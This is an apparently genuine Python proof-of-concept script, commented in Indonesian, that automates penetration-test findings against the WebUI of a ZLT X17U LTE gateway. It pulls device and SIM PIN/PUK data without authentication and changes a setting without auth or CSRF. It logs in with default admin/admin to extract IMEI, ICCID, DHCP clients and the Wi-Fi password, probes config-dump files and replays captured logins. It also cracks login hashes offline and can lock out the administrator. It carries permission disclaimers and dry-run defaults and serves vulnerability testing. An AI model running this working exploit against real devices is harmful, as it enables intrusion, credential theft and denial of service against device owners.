#!/usr/bin/env python3
# by XsanLahci thx to Aurel666
# -*- coding: utf-8 -*-
"""poc_gateway.py - PoC otomasi temuan VAPT gateway ZLT X17U (WebUI aera).

Pemetaan subcommand ke temuan laporan:
  recon     VAPT-01  cek HTTP/HTTPS, redirect, port, metode HTTP, header
  token     VAPT-02  token challenge diambil tanpa autentikasi + uji stabilitas
  preauth   VAPT-04  cmd 1008 (info perangkat) dan cmd 134 (status SIM PIN/PUK)
  dumpcheck  cek endpoint dump config/akun (prepare cmd + file di webroot)
  authed    VAPT-07  login (default admin/admin) lalu tampilkan device info, DHCP, Wi-Fi
  lang      VAPT-05  ubah bahasa tanpa auth/CSRF (default cek nilai saat ini)
  replay    verifikasi request gateway.txt (default DRY-RUN, --send untuk kirim)
  crack     VAPT-02  cracking offline SHA-256(token + password)
  lockout   VAPT-03  DoS login (butuh --confirm; mengunci admin ~300 detik)
  all       rangkaian aman: recon + token + preauth + lang check

Contoh:
  python3 poc_gateway.py recon
  python3 poc_gateway.py token
  python3 poc_gateway.py preauth
  python3 poc_gateway.py authed              # login admin/admin, lihat device info/DHCP/Wi-Fi
  python3 poc_gateway.py lang --check
  python3 poc_gateway.py lang --set ID --restore
  python3 poc_gateway.py replay -f /home/xsan/gateway.txt          # dry-run
  python3 poc_gateway.py replay -f /home/xsan/gateway.txt --send   # kirim (memicu lockout)
  python3 poc_gateway.py crack --hash <64hex> --token <32hex> --wordlist /usr/share/wordlists/rockyou.txt.gz
  python3 poc_gateway.py lockout --confirm --wait
  python3 poc_gateway.py all

Gunakan HANYA pada perangkat milik sendiri atau pengujian dengan izin tertulis.
Default non-destruktif: tidak ada login attempt, tidak ada perubahan konfigurasi
permanen. Perubahan bahasa dikembalikan otomatis (kecuali --no-restore).
"""
import argparse
import base64
import gzip
import hashlib
import http.client
import json
import os
import re
import socket
import ssl
import sys
import time
import urllib.error
import urllib.request
import zlib
from datetime import datetime

VERSION = "1.1"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36")

# UUID perintah WebUI (dari assets/index.92a6e815.js)
UUID = {
    "login": "d2aa9843-494b-4947-9621-a46ec652ecd9",     # cmd 100
    "token": "3830c61a-620d-47da-ae47-33d8401401c4",     # cmd 232
    "init": "9f2861ee-baf8-4038-bab6-774ad4e930b0",      # cmd 1008
    "simlock": "39f661fa-f09d-45c7-a6bb-5525b1d4ef0c",   # cmd 134
    "lang": "63aecc1f-613a-4d86-b1d0-02383085b02c",      # cmd 97
    "config": "55f29f9b-20cd-4d72-ab20-63ba0b4d2a7a",    # cmd 1003
    "device": "ece6b6d4-61c7-4dad-af23-c8249c75c58c",    # cmd 1001
    "dhcp": "5332f5ee-5be9-4843-b85f-1b251aa5f4ff",      # cmd 1000
    "wifi5": "bd9f2e03-1fc4-4b7c-bcda-8bfb6550aa88",    # cmd 211
    "wifi24": "79e44d29-789a-47d5-ab6a-692f43841fc9",    # cmd 2
    "csrf": "f3b70f2f-8721-48c4-87ec-22d8c92dd3c9",      # cmd 233
    "logout": "677d89ca-2e5c-4481-81e3-cb6965ae77da",    # cmd 101
}

PORTS = [53, 80, 443, 22, 23, 8080, 8443, 5555, 7547]

# Endpoint yang berpotensi menghasilkan file dump (config/log/akun).
# Prepare command butuh sesi admin; file hasilnya berada di webroot.
DUMP_ENDPOINTS = [
    ("config export (cmd 180)", "ec57af33-d612-4f06-941c-936636b91fd0",
     "/cfg_export_config_file.conf", None),
    ("firewall/sec export (cmd 522)", "afb139b6-07d7-4f12-bf80-9a2ccc13f744",
     "/tmp_tzwww/sec_export_config_file.conf", None),
    ("export log (cmd 241)", "890b8594-c1da-4c51-ae16-6af77b02fbae",
     "/logs_backup.tar.gz.encode", None),
    ("fulldump log (cmd 585)", "06ccc338-fa67-4c4a-8792-771fffacc7c7", None, None),
    ("cell logger", "69753f2e-5536-4b00-9ac5-2c74651c8499",
     "/tmp_tzwww/CELL_LOGGER.tar.gz", None),
    ("tcpdump log", "263a0c84-e453-49dc-88a3-928eca1a7fbb", "/tcpdump_log.tar",
     {"subcmd": 1, "duration": 1, "ifname": ""}),
]


# --------------------------------------------------------------------------- #
# util
# --------------------------------------------------------------------------- #
def parse_json(text):
    """JSON parser toleran (server kadang mengirim prefix/suffix non-JSON)."""
    if not text:
        return None
    text = text.strip()
    try:
        return json.loads(text)
    except Exception:
        pass
    i, j = text.find("{"), text.rfind("}")
    if i >= 0 and j > i:
        try:
            return json.loads(text[i:j + 1])
        except Exception:
            return None
    return None


def sha256_hex(s):
    return hashlib.sha256(s.encode("latin-1", "ignore")).hexdigest()


def sha256_utf8(s):
    """Hash yang sama dengan sha256.js di WebUI (UTF-8)."""
    return hashlib.sha256(s.encode("utf-8")).hexdigest()


def b64_text(s):
    """Decode string base64 dari API (ssid/key); aman untuk padding kurang."""
    if not s:
        return ""
    t = str(s).strip()
    t += "=" * (-len(t) % 4)
    try:
        return base64.b64decode(t).decode("utf-8", "replace")
    except Exception:
        return ""


def mask_hash(h, keep=8):
    if not h:
        return ""
    h = str(h)
    if len(h) <= keep * 2:
        return h
    return h[:keep] + "*" * (len(h) - keep * 2) + h[-keep:]


def iter_wordlist(path):
    if path.endswith(".gz"):
        fh = gzip.open(path, "rt", encoding="latin-1", errors="ignore")
    else:
        fh = open(path, "rt", encoding="latin-1", errors="ignore")
    with fh:
        for line in fh:
            yield line.rstrip("\r\n")


def tcp_open(host, port, timeout=2.0):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except Exception:
        return False


# --------------------------------------------------------------------------- #
# HTTP client + evidence collector
# --------------------------------------------------------------------------- #
class Gateway:
    def __init__(self, host, scheme="http", timeout=8.0, outdir=None):
        self.host = host
        self.scheme = scheme
        self.timeout = timeout
        self.base = f"{scheme}://{host}"
        self.cgi = f"{self.base}/cgi-bin/http.cgi"
        self.ctx = ssl.create_default_context()
        self.ctx.check_hostname = False
        self.ctx.verify_mode = ssl.CERT_NONE
        self.evidence = []
        self.checks = []
        self.outdir = outdir or f"poc-out-{datetime.now().strftime('%Y%m%d-%H%M%S')}"
        os.makedirs(self.outdir, exist_ok=True)

    # -- records ---------------------------------------------------------- #
    def check(self, vid, name, status, detail=""):
        self.checks.append({"id": vid, "name": name, "status": status, "detail": detail})
        print(f"[{vid}] {name:<44} {status:<6} {detail}")

    def _record(self, kind, request, status, headers, body):
        self.evidence.append({
            "ts": datetime.now().isoformat(timespec="seconds"),
            "kind": kind,
            "request": request,
            "status": status,
            "headers": headers,
            "body": body,
        })

    # -- transport -------------------------------------------------------- #
    def raw(self, path, method="GET", body=None, headers=None):
        """Request mentah via http.client: tidak mengikuti redirect, header apa adanya."""
        port = 443 if self.scheme == "https" else 80
        hdrs = {"User-Agent": UA, "Accept": "*/*"}
        if headers:
            hdrs.update(headers)
        status, resp_headers, data = 0, {}, b""
        try:
            conn = (http.client.HTTPSConnection(self.host, port, timeout=self.timeout, context=self.ctx)
                    if self.scheme == "https" else
                    http.client.HTTPConnection(self.host, port, timeout=self.timeout))
            try:
                conn.request(method, path, body=body, headers=hdrs)
                r = conn.getresponse()
                data = r.read()
                resp_headers = dict(r.getheaders())
                status = r.status
            finally:
                try:
                    conn.close()
                except Exception:
                    pass
        except Exception as ex:
            status, resp_headers, data = 0, {}, f"ERR {ex}".encode()
        enc = (resp_headers.get("Content-Encoding") or resp_headers.get("content-encoding") or "").lower()
        if enc == "gzip":
            try:
                data = gzip.decompress(data)
            except Exception:
                pass
        elif enc == "deflate":
            try:
                data = zlib.decompress(data)
            except Exception:
                pass
        text = data.decode("utf-8", "replace")
        self._record(f"raw:{method} {path}",
                     {"method": method, "path": path, "headers": hdrs},
                     status, resp_headers, text)
        return status, resp_headers, text

    def api(self, cmd, method="GET", session="", extra=None, token=None):
        body = {"cmd": cmd, "method": method, "sessionId": session}
        if token is not None:
            body["token"] = token
        if extra:
            body.update(extra)
        data = json.dumps(body).encode("utf-8")
        headers = {
            "Content-Type": "application/json;charset=UTF-8",
            "Accept": "application/json, text/plain, */*",
            "Origin": self.base,
            "Referer": self.base + "/",
            "User-Agent": UA,
        }
        req = urllib.request.Request(self.cgi, data=data, headers=headers, method="POST")
        status, resp_headers, text = 0, {}, ""
        try:
            with urllib.request.urlopen(req, timeout=self.timeout, context=self.ctx) as r:
                status = r.status
                resp_headers = dict(r.headers)
                text = r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as ex:
            status = ex.code
            resp_headers = dict(ex.headers or {})
            try:
                text = ex.read().decode("utf-8", "replace")
            except Exception:
                text = ""
        except Exception as ex:
            text = f"ERR {ex}"
        # Server kadang mengirim "HTTP/1.0 200 OK" lalu JSON tanpa baris kosong,
        # sehingga JSON terbaca sebagai header pertama. Rekonstruksi body-nya.
        if not text.strip() and resp_headers:
            first = next(iter(resp_headers.items()), None)
            if first and first[0].strip().startswith("{"):
                text = first[0] + ": " + first[1]
        self._record(f"api:{method} cmd={cmd}", body, status, resp_headers, text)
        return parse_json(text), text, status

    # -- evidence --------------------------------------------------------- #
    def finish(self):
        payload = {
            "tool": "poc_gateway.py",
            "version": VERSION,
            "host": self.host,
            "scheme": self.scheme,
            "finished": datetime.now().isoformat(timespec="seconds"),
            "checks": self.checks,
            "http": self.evidence,
        }
        with open(os.path.join(self.outdir, "evidence.json"), "w", encoding="utf-8") as fh:
            json.dump(payload, fh, indent=1, ensure_ascii=False)
        lines = [f"{c['id']:<9} {c['status']:<6} {c['name']}  {c['detail']}" for c in self.checks]
        with open(os.path.join(self.outdir, "summary.txt"), "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines) + "\n")
        print(f"\n[+] bukti disimpan: {os.path.abspath(self.outdir)}/evidence.json")
        counts = {}
        for c in self.checks:
            counts[c["status"]] = counts.get(c["status"], 0) + 1
        print("[+] ringkasan: " + ", ".join(f"{k}={v}" for k, v in sorted(counts.items())))


# --------------------------------------------------------------------------- #
# commands
# --------------------------------------------------------------------------- #
def cmd_recon(gw, args):
    print(f"[*] target {gw.base} ({args.host})")
    open_ports = [p for p in PORTS if tcp_open(args.host, p, min(2.0, args.timeout))]
    gw.check("recon", "port terbuka", "INFO", ",".join(map(str, open_ports)) or "-")

    status, headers, body = gw.raw("/")
    loc = headers.get("Location") or headers.get("location") or ""
    title = ""
    m = re.search(r"<title>(.*?)</title>", body, re.I | re.S)
    if m:
        title = m.group(1).strip()[:60]
    redirects = status in (301, 302, 303, 307, 308) and loc.lower().startswith("https://")
    gw.check("VAPT-01", "HTTP root -> redirect HTTPS", "OK" if redirects else "VULN",
             f"status={status} location={loc or '-'}")
    gw.check("VAPT-01", "HTTP root", "INFO", f"status={status} title={title or '-'}")

    hsts = headers.get("Strict-Transport-Security") or headers.get("strict-transport-security")
    gw.check("VAPT-01", "header HSTS", "INFO", hsts or "tidak ada")
    gw.check("VAPT-01", "header X-Frame-Options", "INFO",
             headers.get("X-Frame-Options") or "tidak ada")

    # HTTPS juga tersedia?
    if args.scheme == "http":
        https_ok = tcp_open(args.host, 443, min(2.0, args.timeout))
        gw.check("VAPT-01", "HTTPS port 443", "INFO", "terbuka" if https_ok else "tertutup")

    # metode HTTP lain pada endpoint CGI
    methods = {}
    for meth in ("OPTIONS", "PUT", "DELETE", "PATCH", "HEAD"):
        st, _, _ = gw.raw("/cgi-bin/http.cgi", method=meth)
        methods[meth] = st
    blocked = all(v in (403, 405, 501) for v in methods.values())
    gw.check("VAPT-01", "metode HTTP lain di CGI", "OK" if blocked else "INFO",
             ",".join(f"{k}={v}" for k, v in methods.items()))


def _get_init(gw):
    js, text, st = gw.api(UUID["init"], "GET", session="")
    return js or {}


def cmd_token(gw, args):
    samples = []
    t0 = time.time()
    for _ in range(6):
        js, _, _ = gw.api(UUID["token"], "GET", session="")
        samples.append((js or {}).get("token", ""))
        time.sleep(0.35)
    t1 = samples[0]
    distinct = len({s for s in samples if s})
    gw.check("VAPT-02", "token challenge tanpa autentikasi", "VULN" if t1 else "OK",
             f"token={mask_hash(t1, 6)} buffer={(js or {}).get('buffer')}")
    gw.check("VAPT-02", "rotasi token (6 sampel / 2 detik)", "INFO",
             f"{distinct} nilai berbeda dalam {time.time()-t0:.1f}s: "
             f"{mask_hash(samples[0], 4)} -> {mask_hash(samples[-1], 4)}")
    gw.check("VAPT-02", "formula hash", "INFO",
             "passwd = SHA-256(token + password)  (index.92a6e815.js)")


def cmd_preauth(gw, args):
    init = _get_init(gw)
    fields = ["board_type", "model_name", "fake_version", "aeraId", "domain",
              "domain_value", "language", "hide_no_account", "support_hex_string"]
    leaked = {k: init.get(k) for k in fields if init.get(k) not in (None, "")}
    gw.check("VAPT-04", "cmd 1008 info perangkat tanpa auth", "VULN" if leaked else "OK",
             "; ".join(f"{k}={mask_hash(v, 4) if k == 'domain_value' else v}"
                       for k, v in leaked.items())[:220])

    js, _, _ = gw.api(UUID["simlock"], "GET", session="")
    sim = {k: (js or {}).get(k) for k in
           ("pin_left_times", "puk_left_times", "lock_pin_flag", "lock_puk_flag", "lock_pin_switch")}
    leaked_sim = {k: v for k, v in sim.items() if v not in (None, "")}
    gw.check("VAPT-04", "cmd 134 status SIM PIN/PUK tanpa auth", "VULN" if leaked_sim else "OK",
             "; ".join(f"{k}={v}" for k, v in leaked_sim.items()))


def cmd_lang(gw, args):
    target_set = getattr(args, "set", None)
    restore = getattr(args, "restore", True)
    init = _get_init(gw)
    cur = str(init.get("language", "")).lower()
    target = (target_set or cur).lower()
    js, _, _ = gw.api(UUID["lang"], "POST", session="",
                      extra={"languageSelect": target_set or init.get("language") or cur})
    ok = bool((js or {}).get("success"))
    gw.check("VAPT-05", "cmd 97 POST tanpa auth/CSRF", "VULN" if ok else "OK",
             f"languageSelect={target_set or cur} resp={json.dumps(js, ensure_ascii=False)[:120]}")

    if target_set:
        after = str(_get_init(gw).get("language", "")).lower()
        changed = after == target
        gw.check("VAPT-05", "perubahan bahasa persisten", "VULN" if changed else "INFO",
                 f"{cur or '-'} -> {after or '-'}")
        if restore and cur and after != cur:
            gw.api(UUID["lang"], "POST", session="",
                   extra={"languageSelect": cur})
            restored = str(_get_init(gw).get("language", "")).lower()
            gw.check("VAPT-05", "restore bahasa awal", "OK" if restored == cur else "INFO",
                     f"{after or '-'} -> {restored or '-'}")
    else:
        gw.check("VAPT-05", "mode cek (tanpa ubah)", "INFO",
                 f"language saat ini={cur or '-'}; pakai --set ID --restore untuk uji penuh")


def cmd_dumpcheck(gw, args):
    print("[*] cek endpoint dump config/akun tanpa autentikasi")
    vuln = False
    for label, cmd, path, extra in DUMP_ENDPOINTS:
        js, raw, _ = gw.api(cmd, "GET", session="", extra=extra)
        msg = (js or {}).get("message") or ""
        success = bool((js or {}).get("success"))
        if msg == "NO_AUTH":
            gw.check("dump", f"prepare {label} (pra-auth)", "OK", "message=NO_AUTH")
        elif success:
            gw.check("dump", f"prepare {label} (pra-auth)", "VULN",
                     f"success tanpa auth: {raw[:120]}")
            vuln = True
        else:
            gw.check("dump", f"prepare {label} (pra-auth)", "INFO",
                     f"message={msg or '(kosong)'} {raw[:80]}")
        if not path:
            continue
        st, hdrs, text = gw.raw(path)
        if st == 200:
            vuln = True
            gw.check("dump", f"GET {path}", "VULN",
                     f"status=200 bytes={len(text)} -> file bisa diunduh tanpa auth")
        elif st == 0:
            gw.check("dump", f"GET {path}", "INFO",
                     "empty reply (file belum ada / handler menutup koneksi)")
        elif st in (403, 404):
            gw.check("dump", f"GET {path}", "OK", f"status={st}")
        else:
            gw.check("dump", f"GET {path}", "INFO", f"status={st} location={hdrs.get('Location', '-')}")
    gw.check("dump", "kesimpulan", "OK" if not vuln else "VULN",
             "tidak ada endpoint dump akun admin tanpa autentikasi" if not vuln
             else "ada endpoint dump yang tidak terlindungi")


def _msg(js):
    if not js:
        return "tidak ada respons"
    return str(js.get("message") or ("success" if js.get("success") else "?"))


def cmd_authed(gw, args):
    """Login (default admin/admin) lalu tampilkan data yang bisa dibaca (read-only)."""
    user = getattr(args, "user", "admin")
    password = getattr(args, "password", "admin")

    tok_js, _, _ = gw.api(UUID["token"], "GET", session="")
    token = (tok_js or {}).get("token", "")
    passwd = sha256_utf8(token + password)
    js, raw, _ = gw.api(UUID["login"], "POST", session="",
                        extra={"username": user, "passwd": passwd, "token": ""})
    sid = (js or {}).get("sessionId", "")
    if not sid:
        detail = _msg(js)
        if (js or {}).get("login_fail") == "fail" or (js or {}).get("login_fail2") == "fail":
            detail = f"login_fail login_time={(js or {}).get('login_time')}"
        gw.check("VAPT-07", f"login {user}", "OK", detail)
        return

    label = "login default admin/admin" if (user == "admin" and password == "admin") else f"login {user}"
    gw.check("VAPT-07", label, "VULN",
             f"user_level={(js or {}).get('user_level')} sessionId={mask_hash(sid, 4)}")

    # ---- device info: cmd 1001 -----------------------------------------
    dev, _, _ = gw.api(UUID["device"], "GET", session=sid)
    if dev and dev.get("success"):
        gw.check("VAPT-07", "device info (cmd 1001)", "VULN",
                 "board={} hw={} fw={}/{} IMSI={} IMEI={} ICCID={} SN={}".format(
                     dev.get("board_type"), dev.get("hwversion"), dev.get("fake_version"),
                     dev.get("idu_firmware_version"), dev.get("IMSI"), dev.get("module_imei"),
                     dev.get("ICCID"), dev.get("device_sn")))
    else:
        gw.check("VAPT-07", "device info (cmd 1001)", "INFO", _msg(dev))

    # ---- DHCP clients: cmd 1000 ---------------------------------------
    dhcp, _, _ = gw.api(UUID["dhcp"], "GET", session=sid)
    clients = (dhcp or {}).get("dhcp_list_info") or []
    if dhcp and dhcp.get("success"):
        desc = "; ".join(
            "{} ({}, {})".format(c.get("hostname") or "-", c.get("ip") or "-", c.get("mac") or "-")
            for c in clients) or "(kosong)"
        gw.check("VAPT-07", "klien DHCP (cmd 1000)", "VULN", f"{len(clients)} klien: {desc}")
    else:
        gw.check("VAPT-07", "klien DHCP (cmd 1000)", "INFO", _msg(dhcp))

    # ---- Wi-Fi 5G (cmd 211) dan 2.4G (cmd 2) --------------------------
    for label, key in (("Wi-Fi cmd 211", "wifi5"), ("Wi-Fi cmd 2", "wifi24")):
        w, _, _ = gw.api(UUID[key], "GET", session=sid,
                         extra={"subcmd": 0, "base64_key": "1"})
        if w and w.get("success"):
            gw.check("VAPT-07", f"{label} SSID/PSK", "VULN",
                     "cmd={} ssid={!r} ssid24G={!r} ssid5G={!r} psk={!r} open={} mac={}".format(
                         w.get("cmd"), b64_text(w.get("ssid")), w.get("ssid24G"),
                         w.get("ssid5G"), b64_text(w.get("key")), w.get("wifiOpen"),
                         w.get("wifimac")))
        else:
            gw.check("VAPT-07", f"{label} SSID/PSK", "INFO", _msg(w))

    # ---- logout (cmd 101) ---------------------------------------------
    if not getattr(args, "no_logout", False):
        csrf, _, _ = gw.api(UUID["csrf"], "GET", session=sid)
        gw.api(UUID["logout"], "POST", session=sid, token=(csrf or {}).get("token", ""))
        gw.check("VAPT-07", "logout (cmd 101)", "INFO", "sesi ditutup")


def parse_curl(text):
    def grab(flag):
        m = re.search(rf"{flag}\s+'([^']*)'", text, re.S)
        if not m:
            m = re.search(rf'{flag}\s+"([^"]*)"', text, re.S)
        return m.group(1) if m else None

    url = grab("--url") or grab("--request")
    data = grab("--data-raw") or grab("--data")
    headers = re.findall(r"-H\s+'([^']*)'", text) or re.findall(r'-H\s+"([^"]*)"', text)
    cookie = grab("-b")
    return url, data, headers, cookie


def cmd_replay(gw, args):
    path = args.file
    if not os.path.exists(path):
        gw.check("replay", "file request", "ERROR", f"tidak ditemukan: {path}")
        return
    text = open(path, encoding="utf-8", errors="replace").read()
    url, data, headers, cookie = parse_curl(text)
    if not url or not data:
        gw.check("replay", "parse curl", "ERROR", "butuh --url dan --data-raw di file")
        return
    body = parse_json(data) or {}
    gw.check("replay", "request terbaca", "INFO",
             f"url={url} cmd={body.get('cmd')} user={body.get('username')} "
             f"passwd={mask_hash(body.get('passwd', ''))}")
    if not args.send:
        gw.check("replay", "mode dry-run", "SKIP",
                 "tambahkan --send untuk mengirim (memicu login attempt/lockout)")
        return

    hdrs = {"Content-Type": "application/json;charset=UTF-8", "Accept": "application/json, text/plain, */*"}
    for h in headers:
        if ":" in h:
            k, v = h.split(":", 1)
            if k.strip().lower() not in ("host", "content-length"):
                hdrs[k.strip()] = v.strip()
    if cookie:
        hdrs["Cookie"] = cookie
    req = urllib.request.Request(url, data=data.encode("utf-8"), headers=hdrs, method="POST")
    status, raw = 0, ""
    try:
        with urllib.request.urlopen(req, timeout=gw.timeout, context=gw.ctx) as r:
            status, raw = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as ex:
        status = ex.code
        raw = ex.read().decode("utf-8", "replace")
    except Exception as ex:
        gw.check("replay", "kirim request", "ERROR", str(ex))
        return
    gw._record("replay", body, status, {}, raw)
    resp = parse_json(raw) or {}
    if resp.get("login_fail") == "fail" or resp.get("login_fail2") == "fail":
        gw.check("replay", "verdict", "OK",
                 "login_fail: replay tidak berlaku (hash terikat token challenge) - bukan auth bypass")
    elif resp.get("sessionId"):
        gw.check("replay", "verdict", "VULN",
                 f"LOGIN BERHASIL sessionId={mask_hash(resp.get('sessionId'), 6)} - replay valid")
    else:
        gw.check("replay", "verdict", "INFO", raw[:160].replace("\n", " "))


def cmd_crack(args):
    target = args.hash.strip().lower()
    token = args.token or ""
    if not re.fullmatch(r"[0-9a-f]{64}", target):
        print("[!] --hash harus 64 hex (SHA-256)")
        return 1
    if not os.path.exists(args.wordlist):
        print(f"[!] wordlist tidak ditemukan: {args.wordlist}")
        return 1
    modes = []
    if args.both:
        modes = [("sha256(token+pass)", lambda w: sha256_hex(token + w)),
                 ("sha256(pass)", lambda w: sha256_hex(w))]
    elif token:
        modes = [("sha256(token+pass)", lambda w: sha256_hex(token + w))]
    else:
        modes = [("sha256(pass)", lambda w: sha256_hex(w))]

    print(f"[*] target hash : {mask_hash(target)}")
    print(f"[*] token       : {mask_hash(token, 6) if token else '(kosong)'}")
    print(f"[*] wordlist    : {args.wordlist}")
    print(f"[*] mode        : {', '.join(m[0] for m in modes)}")
    t0 = time.time()
    n = 0
    found = None
    for word in iter_wordlist(args.wordlist):
        n += 1
        for label, fn in modes:
            if fn(word) == target:
                found = (label, word)
                break
        if found:
            break
        if n % 1000000 == 0:
            sp = n / max(time.time() - t0, 0.001)
            print(f"    ... {n:,} kata ({sp:,.0f}/s)", file=sys.stderr)
    elapsed = max(time.time() - t0, 0.001)
    if found:
        print(f"[VULN] cocok ({found[0]}): {found[1]!r} setelah {n:,} kata / {elapsed:.1f}s")
        return 0
    print(f"[OK] tidak ada kecocokan setelah {n:,} kata / {elapsed:.1f}s "
          f"({n/elapsed:,.0f} hash/s)")
    return 0


def cmd_lockout(gw, args):
    print("[!] PERINGATAN: request login yang salah mengunci admin ~300 detik.")
    if not args.confirm:
        gw.check("VAPT-03", "mode dry-run", "SKIP",
                 "tambahkan --confirm untuk mengirim satu percobaan login gagal")
        return
    fake = hashlib.sha256(os.urandom(16)).hexdigest()
    body = {"username": "admin", "passwd": fake, "token": "",
            "sessionId": "", "cmd": UUID["login"], "method": "POST"}
    js, raw, _ = gw.api(UUID["login"], "POST", session="",
                        extra={"username": "admin", "passwd": fake})
    locked = bool((js or {}).get("login_fail2") == "fail") or bool((js or {}).get("login_time"))
    gw.check("VAPT-03", "satu login gagal memicu lockout",
             "VULN" if locked else "INFO",
             f"login_fail={(js or {}).get('login_fail')} "
             f"login_fail2={(js or {}).get('login_fail2')} "
             f"login_time={(js or {}).get('login_time')}")

    state, _, _ = gw.api(UUID["login"], "GET", session="")
    t = (state or {}).get("login_time")
    gw.check("VAPT-03", "status akun setelah percobaan", "INFO",
             f"login_fail2={(state or {}).get('login_fail2')} login_time={t}")

    if args.wait and t:
        ttl = int(t) if str(t).isdigit() else 300
        print(f"[*] menunggu {ttl}s agar akun pulih ...")
        time.sleep(min(ttl + 5, 420))
        state, _, _ = gw.api(UUID["login"], "GET", session="")
        gw.check("VAPT-03", "akun pulih setelah countdown", "OK",
                 f"login_fail2={(state or {}).get('login_fail2')}")


def cmd_all(gw, args):
    print("=== rangkaian aman (tanpa login attempt) ===")
    cmd_recon(gw, args)
    cmd_token(gw, args)
    cmd_preauth(gw, args)
    cmd_lang(gw, args)
    if args.file:
        cmd_replay(gw, argparse.Namespace(file=args.file, send=False))


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
def main(argv=None):
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--host", default="192.168.0.1", help="IP gateway (default 192.168.0.1)")
    common.add_argument("--scheme", choices=["http", "https"], default="http")
    common.add_argument("--timeout", type=float, default=8.0)
    common.add_argument("--out", default=None, help="direktori bukti")

    p = argparse.ArgumentParser(
        prog="poc_gateway.py",
        description="PoC otomasi temuan VAPT gateway ZLT X17U (aera WebUI). "
                    "Gunakan hanya pada perangkat sendiri/dengan izin.",
        epilog="Contoh: python3 poc_gateway.py recon --host 192.168.0.1")
    p.add_argument("--version", action="version", version=f"%(prog)s {VERSION}")
    sub = p.add_subparsers(dest="cmd", required=True)

    sub.add_parser("recon", parents=[common], help="VAPT-01: HTTP/HTTPS, redirect, port, metode")
    sub.add_parser("token", parents=[common], help="VAPT-02: token challenge tanpa auth")
    sub.add_parser("preauth", parents=[common], help="VAPT-04: info perangkat + SIM PIN/PUK")
    sub.add_parser("dumpcheck", parents=[common], help="cek endpoint dump config/akun (pra-auth)")

    au = sub.add_parser("authed", parents=[common],
                        help="VAPT-07: login (default admin/admin) -> device info, DHCP, Wi-Fi")
    au.add_argument("--user", default="admin")
    au.add_argument("--password", default="admin")
    au.add_argument("--no-logout", action="store_true", help="jangan logout otomatis")

    lp = sub.add_parser("lang", parents=[common], help="VAPT-05: ubah bahasa tanpa auth/CSRF")
    lp.add_argument("--set", default=None, help="nilai bahasa, mis. ID (default: cek nilai saat ini)")
    lp.add_argument("--restore", action="store_true", default=True,
                    help="kembalikan bahasa awal (default aktif)")
    lp.add_argument("--no-restore", dest="restore", action="store_false")
    lp.add_argument("--check", action="store_true", help="hanya cek endpoint (default bila tanpa --set)")

    rp = sub.add_parser("replay", parents=[common], help="verifikasi request gateway.txt")
    rp.add_argument("-f", "--file", default="/home/xsan/gateway.txt")
    rp.add_argument("--send", action="store_true", help="kirim request (memicu login attempt)")

    cp = sub.add_parser("crack", parents=[common], help="VAPT-02: cracking offline sha256(token+pass)")
    cp.add_argument("--hash", required=True, help="hash SHA-256 dari field passwd")
    cp.add_argument("--token", default="", help="token challenge saat hash direkam")
    cp.add_argument("--wordlist", default="/usr/share/wordlists/rockyou.txt.gz")
    cp.add_argument("--both", action="store_true", help="coba sha256(token+pass) dan sha256(pass)")

    lk = sub.add_parser("lockout", parents=[common], help="VAPT-03: DoS login (butuh --confirm)")
    lk.add_argument("--confirm", action="store_true")
    lk.add_argument("--wait", action="store_true", help="tunggu sampai akun pulih")

    ap = sub.add_parser("all", parents=[common], help="rangkaian aman")
    ap.add_argument("--file", default="/home/xsan/gateway.txt")

    args = p.parse_args(argv)

    if args.cmd == "crack":
        return cmd_crack(args)

    gw = Gateway(args.host, args.scheme, args.timeout, args.out)
    print(f"[*] poc_gateway.py {VERSION} | target {gw.base} | bukti: {gw.outdir}")
    try:
        if args.cmd == "recon":
            cmd_recon(gw, args)
        elif args.cmd == "token":
            cmd_token(gw, args)
        elif args.cmd == "preauth":
            cmd_preauth(gw, args)
        elif args.cmd == "dumpcheck":
            cmd_dumpcheck(gw, args)
        elif args.cmd == "authed":
            cmd_authed(gw, args)
        elif args.cmd == "lang":
            cmd_lang(gw, args)
        elif args.cmd == "replay":
            cmd_replay(gw, args)
        elif args.cmd == "lockout":
            cmd_lockout(gw, args)
        elif args.cmd == "all":
            cmd_all(gw, args)
    except KeyboardInterrupt:
        print("\n[!] dihentikan")
    finally:
        gw.finish()
    return 0


if __name__ == "__main__":
    sys.exit(main())
